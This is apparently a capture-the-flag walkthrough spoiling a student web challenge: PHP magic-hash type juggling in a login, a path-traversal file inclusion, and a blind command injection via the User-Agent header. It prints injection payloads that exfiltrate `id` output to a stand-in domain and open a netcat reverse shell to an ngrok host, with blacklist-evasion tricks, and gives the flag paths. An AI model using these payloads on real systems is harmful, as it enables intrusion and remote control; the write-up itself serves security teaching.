# SPOILER

The CTF consist in a series of vulnerabilities interconnected with each other.

The first one that will be encountered is a `Type Juggling`, proper of php, in the <span class="hidden-text"> `login.php` page</span>. The back-end use a token to check if a user is an admin; this token, normally, would be set as a cookie (`account_type`) automatically by logging in thanks to the validation from the database in which are stored `username`, `password` and `account_type`.

<details> 
<summary>Spoiler first vulnerability</summary>
The validation use a loose comparison between the md5 hash of the `account_type` cookie and the md5 hash of the `account_type` string got from the db.
The type juggling can be exploited by using a "<a href="https://salmonsec.com/cheatsheet/type_juggeling#magic-hashes">magic hash</a>" because, as we can see from the table in the <a href="https://www.php.net/manual/en/types.comparisons.php#types.comparisions-loose">PHP documentation</a>, a `string` compared (with the loose comparison) to a `0` will return `true` in a version prior to PHP 8.0.0.

```PHP
echo 0 == "php";
// Output: 1
```

_N.B. The server runs on PHP 7.4.33._
</details>

The second vulnerability is a `Local File Inclusion` that is exploited by a `path traversal`.

<details>
<summary>Spoiler second vulnerability</summary>
The `path traversal` is located in the image of a *golden wall* visible only to an admin user:
<br/>
<img alt="Golden Wall" src="https://user-images.githubusercontent.com/43884655/205119753-1f287c98-96e0-4af7-ad85-ee05c0bf151a.png">

By altering the path retrieved by this image, the attacker will have to try to retrieve the `flag.txt` located in the root directory, being sure to use the more "linux-ish" `..\` symbols, instead of the more "classic" and Windows flavored `../`.

The path, indeed, will be filtered and it will modified in order to delete the `../` symbols inserted by the user.

In the response will be displayed an `img` tag, in which can be found a base64 string that will reveal a string with the path to an `admin.php` page

<details>
<summary>Path to <code>admin.php</code> </summary>
<code>/e7f717ed-d429-4d00-861d-4137d1ef29ab/9709e993-be43-4157-879b-78b647f15ff7/admin.php</code>
</details>

_N.B. Depending if PHP is run on Windows, the eventual `\` will be internally converted into `/`; if not the vice versa (`/` into `\`) holds_
</details>

Lastly, thanks to the latest discovery, we can now access to a page in which there is a `blind rce`

<details>
<summary>Spoiler third vulnerability</summary>
Inside the `admin.php` page can be found some hints that should lead the attacker to pay more attention to the `User-Agent` header of the request. In facts, looking at the code it's pretty straight forward that the `User-Agent` is being logged using `shell_exec`, opening the possibility to an `rce`.

The code sanitize the `User-Agent` with the use of a blacklist, but there are some characters that are still allowed, most importantly `` ` ``, `/`, `$` and `;`.
Also some commands are blacklisted, but this filtering is just a one time sanitization (e.g. things like `netnetcatcat` are allowed, even if `netcat` is not, resulting right in the string `netcat`).

An example of exploitation of this rce can be found in our [`exploit_rce` file](https://github.com/Claudiocli/CyberOffence-Defence2022/blob/main/website/exploit_rce), that is
```
`wget${IFS}https://EVILDOMAIN.COM/$(id)`
`netcacatt${IFS}-e${IFS}/bin/bash${IFS}2.tcp.ngrok.io${IFS}19163`
```
It's visible how in this example it is taken advantage of the one time sanitization and the allowed `` ` ``, in combination with the `$`, which is used to recall the `IFS`, the Internal Field Separator variable, used to bypass the space sanitization.
Understood this, it's relatively easy to setup a reverse shell with ngrok (with the command `./ngrok tcp 22`) and netcat (with the command `sudo nc -nlvp 22`) and so, completing the challenge by retrieving the flag in the path:
<details>
<summary>Path to the final flag</summary>
<code>\e7f717ed-d429-4d00-861d-4137d1ef29ab\9709e993-be43-4157-879b-78b647f15ff7\d5418803-972b-45a9-8ac0-07842dc2b607.txt</code>
</details>
</details>
Retrieve the final flag and... it's done! You did it! Congratulations on completing our "ctf"!
